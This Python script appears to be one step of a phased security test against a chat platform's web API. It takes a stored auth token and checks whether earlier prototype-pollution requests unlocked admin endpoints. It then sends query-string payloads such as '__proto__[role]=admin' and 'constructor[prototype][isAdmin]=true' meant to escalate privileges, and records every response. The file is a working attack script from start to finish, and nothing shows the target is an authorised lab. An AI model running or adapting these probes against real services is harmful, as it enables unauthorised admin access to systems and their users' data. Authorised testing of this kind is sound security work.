# -*- coding: utf-8 -*-
"""Phase6 step4b: after prototype-pollution bodies, check auth state; then query-string pollution probes."""
import json, sys, time
sys.path.insert(0, "../phase4")
import bbr_client as c

TOKEN = open("token_xk5520_p6.txt", encoding="utf-8").read().strip()
BASELINE = {"me": 200, "admin_users": 403, "admin_links": 403, "admin_dashboard": 403,
            "admin_login_user": 404, "settings": 403, "cfg_my": 200, "cfg_public": 200, "site_title": 200}
CHECKS = [
    ("me", "GET", "/api/auth/me", True),
    ("admin_users", "GET", "/api/admin/users", True),
    ("admin_links", "GET", "/api/admin/api-links", True),
    ("admin_dashboard", "GET", "/api/admin/monitoring/dashboard", True),
    ("admin_login_user", "GET", "/api/auth/admin-login-user", True),
    ("settings", "GET", "/api/settings", True),
    ("cfg_my", "GET", "/api/chat-page-config/my", True),
    ("cfg_public", "GET", "/api/chat-page-config/public", False),
    ("site_title", "GET", "/api/settings/public/site_main_title", False),
]
out = {"ts_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "after_posts": [], "qs_probes": [], "after_qs": []}

def check(tag, bucket):
    for name, m, p, auth in CHECKS:
        r = c.send(m, p, token=TOKEN if auth else None)
        j = c.jbody(r, limit=3000)
        s = json.dumps(j, ensure_ascii=False)
        rec = {"name": name, "status": r.get("status"), "body": s[:600],
               "wbpp_present": "wbpp" in s, "changed": r.get("status") != BASELINE.get(name)}
        out[bucket].append(rec)
        print(tag, name, rec["status"], "CHANGED!" if rec["changed"] else "", "wbpp!" if rec["wbpp_present"] else "")
        time.sleep(1.1)

check("AFTER_POSTS", "after_posts")

qs = [
    ("qs_messages", "/api/chat/messages?sessionId=pz2026_wbtestx1_%40xk5520&viewerType=customer&__proto__[role]=admin&constructor[prototype][isAdmin]=true", False),
    ("qs_sessions", "/api/chat/sessions?agentAccount=%40xk5520&__proto__[wbpp]=1", True),
    ("qs_public", "/api/settings/public/site_main_title?__proto__[wbpp]=1", False),
]
for tag, path, auth in qs:
    r = c.send("GET", path, token=TOKEN if auth else None)
    j = c.jbody(r, limit=1500)
    rec = {"tag": tag, "path": path, "auth": auth, "status": r.get("status"), "ms": r.get("ms"),
           "body": json.dumps(j, ensure_ascii=False)[:300]}
    out["qs_probes"].append(rec)
    print("QS", tag, rec["status"], rec["body"][:160])
    time.sleep(1.3)

check("AFTER_QS", "after_qs")
json.dump(out, open("proto_results2.json", "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("DONE")
